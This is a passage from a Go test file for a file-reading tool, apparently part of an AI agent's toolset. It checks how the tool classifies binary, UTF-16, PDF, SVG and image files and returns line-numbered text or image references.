	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	assertBinaryNotice(t, result, filePath, "image/jpeg", len(jpeg))
}

func TestReadFileTool_GzipBytesIsBinary(t *testing.T) {
	gz := minimalGzip()
	filePath := writeTempBytes(t, "archive.gz", gz)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	assertBinaryNotice(t, result, filePath, "gzip", len(gz))
}

func TestReadFileTool_NulBytesIsBinary(t *testing.T) {
	data := []byte("abc\x00def")
	filePath := writeTempBytes(t, "nul.dat", data)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	// A NUL byte with no UTF-16 BOM is decisive evidence of binary content;
	// the sniffed MIME type is not asserted here, only the notice shape.
	assertBinaryNotice(t, result, filePath, "", len(data))
}

func TestReadFileTool_SVGStaysText(t *testing.T) {
	content := "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
		"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"10\" height=\"10\"><rect width=\"10\" height=\"10\"/></svg>\n"
	filePath := writeTempBytes(t, "drawing.svg", []byte(content))

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if strings.HasPrefix(result, "binary file: ") {
		t.Fatalf("expected SVG to be returned as text, got binary notice %q", result)
	}
	if !strings.Contains(result, "1|<?xml") {
		t.Errorf("expected line-numbered XML declaration, got %q", result)
	}
	if !strings.Contains(result, "2|<svg") {
		t.Errorf("expected line-numbered SVG element, got %q", result)
	}
	if !strings.Contains(result, "/svg>") {
		t.Errorf("expected SVG content in output, got %q", result)
	}
}

func TestReadFileTool_UTF16LEWithBOMIsDecoded(t *testing.T) {
	filePath := writeTempBytes(t, "utf16.txt", utf16LEWithBOM("hi\nyo\n"))

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	expected := "1|hi\n2|yo\n3|\n"
	if result != expected {
		t.Errorf("Expected:\n%q\nGot:\n%q", expected, result)
	}
	if strings.ContainsRune(result, 0) {
		t.Errorf("decoded UTF-16 output must not contain a NUL byte, got %q", result)
	}
	if strings.ContainsRune(result, '\uFEFF') {
		t.Errorf("decoded UTF-16 output must not keep the BOM, got %q", result)
	}
}

func TestReadFileTool_UTF16LEWithoutBOMIsBinary(t *testing.T) {
	data := utf16LE("hi\nyo\n")
	filePath := writeTempBytes(t, "utf16-nobom.txt", data)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	// UTF-16 without a BOM is not guessed; the NUL bytes make it binary.
	assertBinaryNotice(t, result, filePath, "", len(data))
}

func TestReadFileTool_BinaryIgnoresInvalidRange(t *testing.T) {
	jpeg := minimalJPEG()
	filePath := writeTempBytes(t, "photo.jpg", jpeg)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `", "start_line": 5, "end_line": 2}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if strings.Contains(result, "Invalid range") {
		t.Errorf("expected binary notice instead of a range error, got %q", result)
	}
	assertBinaryNotice(t, result, filePath, "image/jpeg", len(jpeg))
}

func TestDecodeUTF16_NoBOM(t *testing.T) {
	text, ok := decodeUTF16(utf16LE("hello"))
	if ok || text != "" {
		t.Errorf("decodeUTF16(BOM-less) = (%q, %v), want (\"\", false)", text, ok)
	}

	// Too short to even carry a BOM.
	text, ok = decodeUTF16([]byte{0xFF})
	if ok || text != "" {
		t.Errorf("decodeUTF16(single byte) = (%q, %v), want (\"\", false)", text, ok)
	}

	text, ok = decodeUTF16(nil)
	if ok || text != "" {
		t.Errorf("decodeUTF16(nil) = (%q, %v), want (\"\", false)", text, ok)
	}
}

func TestDecodeUTF16_DropsTrailingOddByte(t *testing.T) {
	// BOM + one code unit ('h') + a stray trailing byte that cannot form a unit.
	data := []byte{0xFF, 0xFE, 'h', 0x00, 0x41}
	text, ok := decodeUTF16(data)
	if !ok {
		t.Fatalf("decodeUTF16(%x) = (_, false), want true", data)
	}
	if text != "h" {
		t.Errorf("decodeUTF16(%x) = %q, want %q", data, text, "h")
	}
}

func TestDecodeUTF16_SurrogatePairEmoji(t *testing.T) {
	data := utf16LEWithBOM("\U0001F600")
	// Sanity check the fixture: BOM (2) + a surrogate pair (2 units = 4 bytes).
	if len(data) != 2+4 {
		t.Fatalf("fixture should be a BOM plus one surrogate pair, got %d bytes: % x", len(data), data)
	}

	text, ok := decodeUTF16(data)
	if !ok {
		t.Fatal("decodeUTF16(emoji) = (_, false), want true")
	}
	if text != "\U0001F600" {
		t.Errorf("decodeUTF16(emoji) = %q, want %q", text, "\U0001F600")
	}
	if runes := []rune(text); len(runes) != 1 {
		t.Errorf("expected a single rune for the emoji, got %d: %q", len(runes), text)
	}
}

// TestReadFileTool_CSVStartingWithBMWStaysText is a regression test for a trap
// that only appears when a MIME sniffer is used to decide binary-ness:
// http.DetectContentType reads the leading "BM" as the BMP (image/bmp) magic,
// so a sniffing classifier would refuse a plain CSV. The fixture is text.
func TestReadFileTool_CSVStartingWithBMWStaysText(t *testing.T) {
	content := "BMW,320i,2020\nAudi,A4,2021\n"
	data := []byte(content)
	filePath := writeTempBytes(t, "cars.csv", data)

	// Pin the trap: this test only means something while the sniffer alone
	// would have misclassified the file as an image.
	if mime := http.DetectContentType(data); !strings.Contains(mime, "image/bmp") {
		t.Fatalf("fixture no longer trips the sniffer: http.DetectContentType = %q, want it to contain %q", mime, "image/bmp")
	}

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if strings.Contains(result, "binary file") {
		t.Fatalf("expected CSV to be returned as text, got binary notice %q", result)
	}
	if !strings.Contains(result, "1|BMW,320i,2020") {
		t.Errorf("expected line-numbered first line, got %q", result)
	}
	if !strings.Contains(result, "2|Audi,A4,2021") {
		t.Errorf("expected line-numbered second line, got %q", result)
	}
}

// TestReadFileTool_BackspaceLogStaysText covers the same trap from the other
// side: backspace bytes are control characters that http.DetectContentType
// rejects as binary, but a progress log ending in "20%" is perfectly readable
// text and must be returned as such.
func TestReadFileTool_BackspaceLogStaysText(t *testing.T) {
	content := "Progress 10%\b\b\b20%\nDone\n"
	data := []byte(content)
	filePath := writeTempBytes(t, "progress.log", data)

	// Pin the trap: the sniffer alone calls this octet-stream.
	if mime := http.DetectContentType(data); mime != "application/octet-stream" {
		t.Fatalf("fixture no longer trips the sniffer: http.DetectContentType = %q, want %q", mime, "application/octet-stream")
	}

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if strings.Contains(result, "binary file") {
		t.Fatalf("expected log to be returned as text, got binary notice %q", result)
	}
	if !strings.Contains(result, "1|Progress 10%\b\b\b20%") {
		t.Errorf("expected line-numbered progress line, got %q", result)
	}
	if !strings.Contains(result, "2|Done") {
		t.Errorf("expected line-numbered second line, got %q", result)
	}
}

// TestReadFileTool_PDFPrefixIsBinary covers the explicit "%PDF-" check: the
// fixture has no NUL byte at all, so IsBinary alone returns false and only the
// prefix check can refuse it.
func TestReadFileTool_PDFPrefixIsBinary(t *testing.T) {
	data := []byte("%PDF-1.7\n1 0 obj\n<<>>\nendobj\n")
	if IsBinary(data) {
		t.Fatalf("fixture must contain no NUL byte so IsBinary does not fire, got % x", data)
	}
	filePath := writeTempBytes(t, "doc.pdf", data)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	assertBinaryNotice(t, result, filePath, "application/pdf", len(data))
}

// --- read_file image branch -------------------------------------------------
//
// A real, decodable image takes the image branch (before the binary check,
// because images contain NUL bytes) and yields an ImageRef plus a one-line
// summary; a blob that merely sniffs as an unsupported image MIME gets a
// dedicated notice, and a stub JPEG that fails to decode must still fall
// through to the binary notice rather than be swallowed by that message.

// encodeTestImage produces a real, decodable image of the given size encoded as
// "jpeg" or "png".
func encodeTestImage(t *testing.T, format string, width, height int) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, width, height))
	var buf bytes.Buffer
	var err error
	switch format {
	case "jpeg":
		err = jpeg.Encode(&buf, img, &jpeg.Options{Quality: 85})
	case "png":
		err = png.Encode(&buf, img)
	default:
		t.Fatalf("unsupported test image format %q", format)
	}
	if err != nil {
		t.Fatalf("%s.Encode: %v", format, err)
	}
	return buf.Bytes()
}

func TestReadFileTool_ImageReturnsImageRef(t *testing.T) {
	tests := []struct {
		name     string
		format   string
		fileName string
		wantMime string
		width    int
		height   int
	}{
		{
			name: "jpeg", format: "jpeg", fileName: "photo.jpg",
			wantMime: "image/jpeg", width: 64, height: 48,
		},
		{
			name: "png", format: "png", fileName: "diagram.png",
			wantMime: "image/png", width: 40, height: 30,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			data := encodeTestImage(t, tt.format, tt.width, tt.height)
			filePath := writeTempBytes(t, tt.fileName, data)
			args := json.RawMessage(`{"path": "` + filePath + `"}`)

			// The default tool has no vision probe: the image branch is not
			// gated on vision, only the description sentence is.
			tool := NewReadFileTool()

			out, err := tool.ExecuteWithImages(context.Background(), args)
			if err != nil {
				t.Fatalf("ExecuteWithImages() error = %v", err)
			}
			if len(out.Images) != 1 {
				t.Fatalf("len(out.Images) = %d, want 1", len(out.Images))
			}
			ref := out.Images[0]
			if ref.Name != filepath.Base(filePath) {
				t.Errorf("ImageRef.Name = %q, want %q", ref.Name, filepath.Base(filePath))
			}
			if ref.Mime != tt.wantMime {
				t.Errorf("ImageRef.Mime = %q, want %q", ref.Mime, tt.wantMime)
			}
			// The tool read the file already; it must hand the bytes over so the
			// session does not read the path a second time.
			if ref.Data == nil {
				t.Error("ImageRef.Data = nil, want the file bytes")
			} else if !bytes.Equal(ref.Data, data) {
				t.Errorf("ImageRef.Data (%d bytes) is not byte-equal to the file contents (%d bytes)", len(ref.Data), len(data))
			}

			wantText := fmt.Sprintf("Image file: %s (%s, %dx%d)", filePath, tt.wantMime, tt.width, tt.height)
			if out.Text != wantText {
				t.Errorf("Text = %q, want %q", out.Text, wantText)
			}
		})
	}
}

func TestReadFileTool_UnsupportedImageFormatMessage(t *testing.T) {
	// RIFF + four NUL bytes + "WEBPVP" is the WebP magic http.DetectContentType
	// looks for (it masks the byte after "WEBP" against 'V' and 'P'), so the
	// blob sniffs as image/webp while the NUL bytes make IsBinary true. Go's
	// image package has no WebP decoder, so DecodeConfig fails and the image
	// branch falls through to the unsupported-image notice.
	riffWebP := append([]byte("RIFF\x00\x00\x00\x00WEBPVP"), make([]byte, 32)...)
	if mime := http.DetectContentType(riffWebP); mime != "image/webp" {
		t.Fatalf("fixture must sniff as image/webp, got %q", mime)
	}
	if !IsBinary(riffWebP) {
		t.Fatal("fixture must be binary so it reaches the notice branch")
	}
	filePath := writeTempBytes(t, "picture.webp", riffWebP)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	want := fmt.Sprintf("image file: %s (image/webp) — this image format is not supported; convert it to PNG, JPEG or GIF.", filePath)
	if result != want {
		t.Errorf("Execute() =\n%q\nwant:\n%q", result, want)
	}
}

func TestReadFileTool_StubJPEGStillGetsBinaryNotice(t *testing.T) {
	jpeg := minimalJPEG()
	filePath := writeTempBytes(t, "stub.jpg", jpeg)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	// image/jpeg is a supported MIME, so a JPEG that fails to decode must not
	// be turned into the unsupported-format message.
	assertBinaryNotice(t, result, filePath, "image/jpeg", len(jpeg))
}

func TestReadFileTool_DescriptionGatesImageSentence(t *testing.T) {
	const baseDesc = "Read the content of a file. Output lines use '<line_number>|<content>' with no extra space after '|'; everything after '|' is exact file content."
	const visionSentence = " Image files are returned as an image; a session can attach up to "
	wantVisionDesc := baseDesc + visionSentence + fmt.Sprintf("%d images.", common.MaxImagesPerSession)

	if got := NewReadFileTool().Description(); got != baseDesc {
		t.Errorf("NewReadFileTool().Description() =\n%q\nwant:\n%q", got, baseDesc)
	}
	if got := NewReadFileToolWithCaps(common.Capabilities{Vision: func() bool { return false }}).Description(); got != baseDesc {
		t.Errorf("Description() with vision=false =\n%q\nwant:\n%q", got, baseDesc)
	}
	if got := NewReadFileToolWithCaps(common.Capabilities{Vision: func() bool { return true }}).Description(); got != wantVisionDesc {
		t.Errorf("Description() with vision=true =\n%q\nwant:\n%q", got, wantVisionDesc)
	}
}
